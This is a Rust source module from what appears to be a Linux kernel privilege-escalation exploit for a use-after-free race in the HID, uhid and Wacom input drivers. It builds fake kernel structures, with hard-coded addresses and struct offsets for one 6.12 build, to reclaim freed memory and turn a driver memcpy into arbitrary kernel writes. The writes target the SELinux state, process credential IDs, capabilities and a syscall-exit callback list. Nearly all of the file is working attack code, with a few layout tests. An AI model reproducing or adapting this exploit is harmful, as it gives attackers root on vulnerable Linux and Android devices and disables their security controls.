//! Fake reclaim payloads for the shared->pen race.
//!
//! Two objects (layout contract verified on this build):
//!   - the 7800-byte skb payload lands in the freed `struct hid_device`
//!     slot (`f`); it carries only the hid_device image: report_enum hash,
//!     driver_input_lock, claimed, driver and an empty debug_list, with
//!     pointers into the anchor device;
//!   - the anchor is the input_buf of our own uhid device (`u + 0x56`),
//!     holding fake hid_report / hid_field[] / hid_driver / ll_driver.
//!
//! Write primitive (6.12 hid-core): `report->size = 0`, an EMPTY
//! field_entry_list and VARIABLE fields take the regular-processing path;
//! `hid_input_var_field()` ends with
//!
//!     memcpy(field->value, field->new_value, report_count * 4)
//!
//! where `new_value` was filled from the rerouted report bits
//! (`report_offset + n*report_size`, width `report_size`).

pub const PAYLOAD_LEN: usize = 7800;
/// rodata "Wacom HID" (features.name for the HID_ANY_ID entry), link time.
pub const RODATA_WACOM_HID: u64 = 0xffff_ffc0_818c_d64b;
/// `hid_open_report` — kCFI-compatible `int (struct hid_device *)`; used as
/// the fake ll_driver->start so hid_hw_start() fails closed (dev_rdesc NULL
/// -> WARN + -ENODEV).
pub const HID_OPEN_REPORT_LINK: u64 = 0xffff_ffc0_80e8_351c;
pub const W_PAYLOAD_LEN: usize = 1664;
pub const ANCHOR_LEN: usize = 0x1000;
pub const MAX_STORES: usize = 8;

// hid_device (6.12.58 gdf8d34 BTF)
const HD_REPORT_ENUM: usize = 0x50;
const HD_RID_HASH: usize = 0x68;
const HD_SEM: usize = 0x18b8;
const HD_DRIVER: usize = 0x1c60;
const HD_LL_DRIVER: usize = 0x1c70;
const HD_CLAIMED: usize = 0x1ce8;
const HD_DEBUG: usize = 0x1e48;
const HD_DEBUG_LIST: usize = 0x1e68;

// anchor layout (offsets inside the 4 KiB input_buf data)
const A_REPORT: usize = 0x100;
const A_FIELDS: usize = 0xa00;
const A_LL: usize = 0xb00;
const A_USAGES: usize = 0xc00;
const A_SRC: usize = 0xd00;
const A_DRIVER: usize = 0xe00;

#[derive(Clone, Copy, Debug)]
pub struct Store {
    pub target: u64,
    /// bit offset inside the rerouted report body
    pub offset: u32,
    /// bits per element (<= 32)
    pub size: u32,
    /// elements (memcpy width = count * 4 bytes)
    pub count: u32,
}

impl Store {
    pub fn validate(&self) -> Result<(), String> {
        if self.target < 0xffff_0000_0000_0000 {
            return Err(format!("reject non-kernel target {:#x}", self.target));
        }
        if self.size == 0 || self.size > 32 || self.count == 0 || self.count > 2 {
            return Err(format!("bad spec {:?}", self));
        }
        Ok(())
    }
}

fn put_u32(b: &mut [u8], off: usize, v: u32) {
    b[off..off + 4].copy_from_slice(&v.to_le_bytes());
}

fn put_u64(b: &mut [u8], off: usize, v: u64) {
    b[off..off + 8].copy_from_slice(&v.to_le_bytes());
}

/// Anchor payload for `UHID_INPUT2` on the anchor device at address `u`.
/// `a_data = u + 0x56`; everything inside is anchor-relative.
pub fn build_anchor_data(u: u64, stores: &[Store]) -> Result<Vec<u8>, String> {
    if stores.is_empty() || stores.len() > MAX_STORES {
        return Err(format!("store count {}", stores.len()));
    }
    for s in stores {
        s.validate()?;
    }
    let a = u + 0x56;
    let mut d = vec![0u8; ANCHOR_LEN];
    d[0] = 1;
    d[1] = 1;

    // fake hid_report: empty self field_entry_list, id 3, input type.
    let r = A_REPORT;
    put_u64(&mut d, r + 0x20, a + (r + 0x20) as u64);
    put_u64(&mut d, r + 0x28, a + (r + 0x20) as u64);
    put_u32(&mut d, r + 0x30, 3);
    put_u32(&mut d, r + 0x34, 0);
    for i in 0..stores.len() {
        put_u64(&mut d, r + 0x40 + i * 8, a + (A_FIELDS + i * 0x88) as u64);
    }
    put_u32(&mut d, r + 0x848, stores.len() as u32);
    put_u32(&mut d, r + 0x84c, 0); // report->size = 0 (regular path)

    // one VARIABLE hid_field per store
    for (i, s) in stores.iter().enumerate() {
        let f = A_FIELDS + i * 0x88;
        put_u64(&mut d, f + 0x10, a + (A_USAGES + i * 0x10) as u64);
        put_u32(&mut d, f + 0x18, 1); // maxusage
        put_u32(&mut d, f + 0x1c, 0x02); // HID_MAIN_ITEM_VARIABLE
        put_u32(&mut d, f + 0x20, s.offset);
        put_u32(&mut d, f + 0x24, s.size);
        put_u32(&mut d, f + 0x28, s.count);
        put_u64(&mut d, f + 0x30, s.target); // value
        put_u64(&mut d, f + 0x38, a + (A_SRC + i * 8) as u64); // new_value
        put_u32(&mut d, f + 0x48, 0); // logical_minimum
        put_u32(&mut d, f + 0x4c, 0x7fff_ffff);
        put_u64(&mut d, f + 0x68, a + r as u64); // report
    }
    Ok(d)
}

/// The 7800-byte skb payload reclaiming the freed hid_device slot `f`.
pub fn build_hid_payload(f: u64, anchor: u64) -> Vec<u8> {
    let a = anchor + 0x56;
    let mut p = vec![0u8; PAYLOAD_LEN];

    put_u32(&mut p, HD_REPORT_ENUM, 1); // numbered
    put_u64(&mut p, HD_RID_HASH + 3 * 8, a + A_REPORT as u64);

    // driver_input_lock semaphore: count=1, empty self wait_list at f
    let wl = f + HD_SEM as u64 + 8;
    put_u32(&mut p, HD_SEM, 0);
    put_u32(&mut p, HD_SEM + 4, 1);
    put_u64(&mut p, HD_SEM + 8, wl);
    put_u64(&mut p, HD_SEM + 16, wl);

    put_u64(&mut p, HD_DRIVER, a + A_DRIVER as u64);
    put_u64(&mut p, HD_LL_DRIVER, a + A_LL as u64);
    put_u32(&mut p, HD_CLAIMED, 0);
    put_u64(&mut p, HD_DEBUG, 0);

    let dl = f + HD_DEBUG_LIST as u64;
    put_u64(&mut p, HD_DEBUG_LIST, dl);
    put_u64(&mut p, HD_DEBUG_LIST + 8, dl);
    p
}

/// W = fake `struct wacom` reclaiming the pen's devm slot (kmalloc-2048).
/// The devres header occupies the first 0x80 bytes of the allocation, so the
/// driver's `struct wacom *` is payload + 0x80.
/// Offsets (wacom-relative, BTF): features @0x2a8 (type @+0x18=0x2c0,
/// device_type @+0x38=0x2e0), hdev @0x3d8.
pub fn build_w(f: u64, x: u64, slide: u64) -> Vec<u8> {
    const D: usize = 0x80;
    let _ = f;
    let mut p = vec![0u8; W_PAYLOAD_LEN];
    put_u64(&mut p, D + 0x2a8, RODATA_WACOM_HID.wrapping_add(slide));
    put_u32(&mut p, D + 0x2c0, 53); // WACOM_TYPE_HID_GENERIC
    let dt: u32 = std::env::var("P3_W_DT").ok().and_then(|v| v.parse().ok()).unwrap_or(1);
    put_u32(&mut p, D + 0x2e0, dt); // WACOM_DEVICETYPE_PEN
    put_u64(&mut p, D + 0x3d8, x); // hdev
    p
}

/// X = fake hid_device (8 KiB skb) that W->hdev points at.  Port of the
/// reference P3 layout with this build's offsets: INPUT enum numbered +
/// hash[3] -> fake report id 3 -> one VARIABLE field whose `value` is the
/// write target; FEATURE enum left as an empty self-list (wacom_parse_hid
/// walks it); dev.driver_data -> embedded fake wacom Y; fake driver/ll.
pub fn build_x(x: u64, canary: u64, slide: u64) -> Vec<u8> {
    let mut p = vec![0u8; PAYLOAD_LEN];
    let a = |off: usize| x + off as u64;
    put_u16_at(&mut p, 0x34, 6); // bus = BUS_VIRTUAL
    // dev_rdesc stays NULL: ll->start = hid_open_report returns -ENODEV
    // immediately and hid_hw_start aborts (reference-proven on this build).

    // INPUT report_enum[0]: numbered, empty list, hash[3] -> report @0x800
    put_u32(&mut p, 0x50, 1);
    put_u64(&mut p, 0x58, a(0x58));
    put_u64(&mut p, 0x60, a(0x58));
    put_u64(&mut p, 0x68 + 24, a(0x800));
    // FEATURE enum empty self-list @0x1088 (report_list walked by parse_hid)
    put_u64(&mut p, 0x1088, a(0x1088));
    put_u64(&mut p, 0x1090, a(0x1088));

    // fake hid_report @0x800
    put_u64(&mut p, 0x800 + 0x20, a(0x820));
    put_u64(&mut p, 0x800 + 0x28, a(0x820));
    put_u32(&mut p, 0x800 + 0x30, 3);
    put_u32(&mut p, 0x800 + 0x34, 0);
    put_u64(&mut p, 0x800 + 0x40, a(0x1110));
    put_u32(&mut p, 0x800 + 0x848, 1);
    put_u32(&mut p, 0x800 + 0x84c, 16); // report bits = size 8 * count 2
    put_u64(&mut p, 0x800 + 0x850, x);

    // fake hid_field @0x1110: VARIABLE, 2 x 8-bit from report byte 0
    put_u64(&mut p, 0x1110 + 0x10, a(0x1320)); // usage
    put_u32(&mut p, 0x1110 + 0x18, 2);
    put_u32(&mut p, 0x1110 + 0x1c, 0x02);
    put_u32(&mut p, 0x1110 + 0x20, 0);
    put_u32(&mut p, 0x1110 + 0x24, 8);
    put_u32(&mut p, 0x1110 + 0x28, 2);
    put_u64(&mut p, 0x1110 + 0x30, canary);
    put_u64(&mut p, 0x1110 + 0x38, a(0x1300)); // new_value
    put_u32(&mut p, 0x1110 + 0x48, 0);
    put_u64(&mut p, 0x1110 + 0x68, a(0x800));

    // driver_input_lock semaphore
    put_u32(&mut p, 0x18b8, 0);
    put_u32(&mut p, 0x18bc, 1);
    put_u64(&mut p, 0x18c0, a(0x18c0));
    put_u64(&mut p, 0x18c8, a(0x18c0));

    // dev.driver_data -> embedded fake wacom Y; devres lock/head consistent
    put_u64(&mut p, 0x1968, a(0x1480));
    put_u32(&mut p, 0x1480 + 0x2c0, 53); // Y wacom_wac.features.type
    put_u32(&mut p, 0x1480 + 0x2e0, 1); // device_type = PEN
    put_u32(&mut p, 0x18d0 + 0x300, 0);
    put_u64(&mut p, 0x18d0 + 0x308, a(0x18d0 + 0x308));
    put_u64(&mut p, 0x18d0 + 0x310, a(0x18d0 + 0x308));

    // fake hid_driver @0x1a80 (all callbacks NULL) and ll_driver @0x1a00
    put_u64(&mut p, 0x1c60, a(0x1a80));
    put_u64(&mut p, 0x1c70, a(0x1a00));
    put_u64(&mut p, 0x1a00, HID_OPEN_REPORT_LINK.wrapping_add(slide));
    put_u32(&mut p, 0x1a00 + 0x60, 0);
    put_u32(&mut p, 0x1ce8, 0); // claimed
    put_u32(&mut p, 0x38, 0x056a); // vendor: match the write group's devices
    put_u32(&mut p, 0x3c, 0x318); // product
    put_str(&mut p, 0x1d18, "p3pen");
    put_str(&mut p, 0x1d98, "uhidwt/99");
    let dl = a(0x1e68);
    put_u64(&mut p, 0x1e68, dl);
    put_u64(&mut p, 0x1e70, dl);
    p
}

/// Field-driven variant of build_x: same hid_device frame, but the INPUT
/// report carries up to three VARIABLE fields, each writing count u32 slots
/// (count*4 bytes) to its own target.  Staging lives at 0x868+i*0x40, the
/// usage array at 0x1380.  Field i sits at 0x1110 / 0x1200 / 0x1290.
pub fn build_x_plan(x: u64, slide: u64, fields: &[(u32, u32, u32, u64)]) -> Vec<u8> {
    let base = build_x(x, 0, slide);
    let mut p = base;
    let a = |off: usize| x + off as u64;
    let n = fields.len().min(3);
    let wmin: i32 = std::env::var("P3_WMIN").ok().and_then(|v| v.parse().ok()).unwrap_or(0);
    // Reset the default one-field tree, then rebuild it from the plan.
    put_u32(&mut p, 0x800 + 0x848, n as u32);
    // Field spans may exceed the 7-byte forwarded payload; hid-core pads
    // cdata to report->size with zeros, so advertise the widest span.
    let bits = std::env::var("P3_WRSIZE")
        .ok()
        .and_then(|v| v.parse::<u32>().ok())
        .unwrap_or_else(|| {
            fields
                .iter()
                .take(n)
                .map(|f| f.0.saturating_add(f.1.saturating_mul(f.2)))
                .max()
                .unwrap_or(0)
        });
    put_u32(&mut p, 0x800 + 0x84c, bits);
    for i in 0..n {
        let (off, size, count, target) = fields[i];
        let f = if i == 0 { 0x1110 } else { 0x1200 + (i - 1) * 0x90 };
        let stage = 0x868 + i * 0x40;
        put_u64(&mut p, 0x800 + 0x40 + i * 8, a(f));
        put_u64(&mut p, f + 0x10, a(0x1380));
        put_u32(&mut p, f + 0x18, count);
        put_u32(&mut p, f + 0x1c, 0x02); // HID_MAIN_ITEM_VARIABLE
        put_u32(&mut p, f + 0x20, off);
        put_u32(&mut p, f + 0x24, size);
        put_u32(&mut p, f + 0x28, count);
        put_u64(&mut p, f + 0x30, target);
        put_u64(&mut p, f + 0x38, a(stage));
        put_u32(&mut p, f + 0x48, wmin as u32);
        put_u64(&mut p, f + 0x68, a(0x800));
    }
    p
}

fn put_u16_at(b: &mut [u8], off: usize, v: u16) {
    b[off..off + 2].copy_from_slice(&v.to_le_bytes());
}

fn put_str(b: &mut [u8], off: usize, s: &str) {
    let n = s.len().min(b.len() - off - 1);
    b[off..off + n].copy_from_slice(&s.as_bytes()[..n]);
}

/// Race-A stores: selinux_state dword, cred ids, cap_effective and the
/// sys_exit callback list.  Bit plan for the pad body (`data[2..]`):
///   bits 16..23 = body byte 2 (payload byte 1) ... body bytes carry the
///   value template; zeros are read from the trailing zero bytes.
pub fn race_a_stores(selinux_state: u64, cred: u64, sys_exit_funcs: u64) -> Vec<Store> {
    vec![
        Store { target: selinux_state, offset: 16, size: 32, count: 1 },
        Store { target: cred + 0x08, offset: 56, size: 16, count: 2 },
        Store { target: cred + 0x18, offset: 56, size: 16, count: 2 },
        Store { target: cred + 0x40, offset: 56, size: 16, count: 2 },
        Store { target: sys_exit_funcs, offset: 56, size: 16, count: 2 },
    ]
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn anchor_layout_self_consistent() {
        let u = 0xffff_8888_0000_0000u64;
        let stores = race_a_stores(0xffff_aaaa_0000_0000, 0xffff_bbbb_0000_0000, 0xffff_cccc_0000_0000);
        let d = build_anchor_data(u, &stores).unwrap();
        assert_eq!(d.len(), ANCHOR_LEN);
        let a = u + 0x56;
        let rd = |b: &[u8], o: usize| u64::from_le_bytes(b[o..o + 8].try_into().unwrap());
        assert_eq!(rd(&d, A_REPORT + 0x20), a + (A_REPORT + 0x20) as u64);
        assert_eq!(rd(&d, A_REPORT + 0x40), a + A_FIELDS as u64);
        assert_eq!(rd(&d, A_FIELDS + 0x30), 0xffff_aaaa_0000_0000);
        assert_eq!(rd(&d, A_FIELDS + 0x38), a + A_SRC as u64);
    }

    #[test]
    fn payload_layout_self_consistent() {
        let f = 0xffff_9999_0000_0000u64;
        let u = 0xffff_8888_0000_0000u64;
        let p = build_hid_payload(f, u);
        assert_eq!(p.len(), PAYLOAD_LEN);
        let a = u + 0x56;
        let rd = |o: usize| u64::from_le_bytes(p[o..o + 8].try_into().unwrap());
        assert_eq!(u32::from_le_bytes(p[HD_REPORT_ENUM..HD_REPORT_ENUM + 4].try_into().unwrap()), 1);
        assert_eq!(rd(HD_RID_HASH + 24), a + A_REPORT as u64);
        assert_eq!(u32::from_le_bytes(p[HD_SEM + 4..HD_SEM + 8].try_into().unwrap()), 1);
        assert_eq!(rd(HD_SEM + 8), f + HD_SEM as u64 + 8);
        assert_eq!(rd(HD_DRIVER), a + A_DRIVER as u64);
        assert_eq!(rd(HD_DEBUG_LIST), f + HD_DEBUG_LIST as u64);
    }
}

/// Extended X for the deterministic freeze: adds a CONTACTMAX FEATURE
/// report (id 1, 16 bits) to the FEATURE enum and routes its GET through
/// the real `uhid_hid_raw_request` with `driver_data` = the anchor uhid
/// device, so the work blocks in our report wait while we free + spray.
pub fn build_x_ext(x: u64, canary: u64, slide: u64, anchor_u: u64) -> Vec<u8> {
    let mut p = build_x(x, canary, slide);
    let a = |off: usize| x + off as u64;

    // FEATURE enum: numbered, list -> feature report, hash[1] -> report
    put_u32(&mut p, 0x1080, 1);
    put_u64(&mut p, 0x1088, a(0x1000));
    put_u64(&mut p, 0x1090, a(0x1000));
    put_u64(&mut p, 0x1098 + 8, a(0x1000)); // hash[1]

    // feature report @0x1000: id 1, type feature, one field, 16 bits
    put_u64(&mut p, 0x1000, a(0x1088)); // list.next -> enum head
    put_u64(&mut p, 0x1008, a(0x1088));
    put_u32(&mut p, 0x1030, 1); // id
    put_u32(&mut p, 0x1034, 2); // HID_FEATURE_REPORT
    put_u64(&mut p, 0x1040, a(0x1200)); // field[0]
    put_u32(&mut p, 0x1848, 1); // maxfield
    put_u32(&mut p, 0x184c, 16); // size bits

    // feature hid_field @0x1200: VARIABLE, 16 bits, value -> scratch
    put_u64(&mut p, 0x1200 + 0x10, a(0x13a0)); // usage
    put_u32(&mut p, 0x1200 + 0x18, 1);
    put_u32(&mut p, 0x1200 + 0x1c, 0x02);
    put_u32(&mut p, 0x1200 + 0x20, 0);
    put_u32(&mut p, 0x1200 + 0x24, 16);
    put_u32(&mut p, 0x1200 + 0x28, 1);
    put_u64(&mut p, 0x1200 + 0x30, a(0x1640)); // value -> scratch (write)
    put_u64(&mut p, 0x1200 + 0x38, a(0x1650)); // new_value
    put_u32(&mut p, 0x1200 + 0x48, 0);
    put_u64(&mut p, 0x1200 + 0x68, a(0x1000)); // report
    // usage[0].hid = HID_DG_CONTACTMAX
    put_u32(&mut p, 0x13a0, 0x000d_0055);

    // ll_driver->raw_request and driver_data
    put_u64(&mut p, 0x1a00 + 0x40, crate::profile::UHID_HID_RAW_REQUEST.wrapping_add(slide));
    put_u64(&mut p, 0x1e18, anchor_u);
    p
}
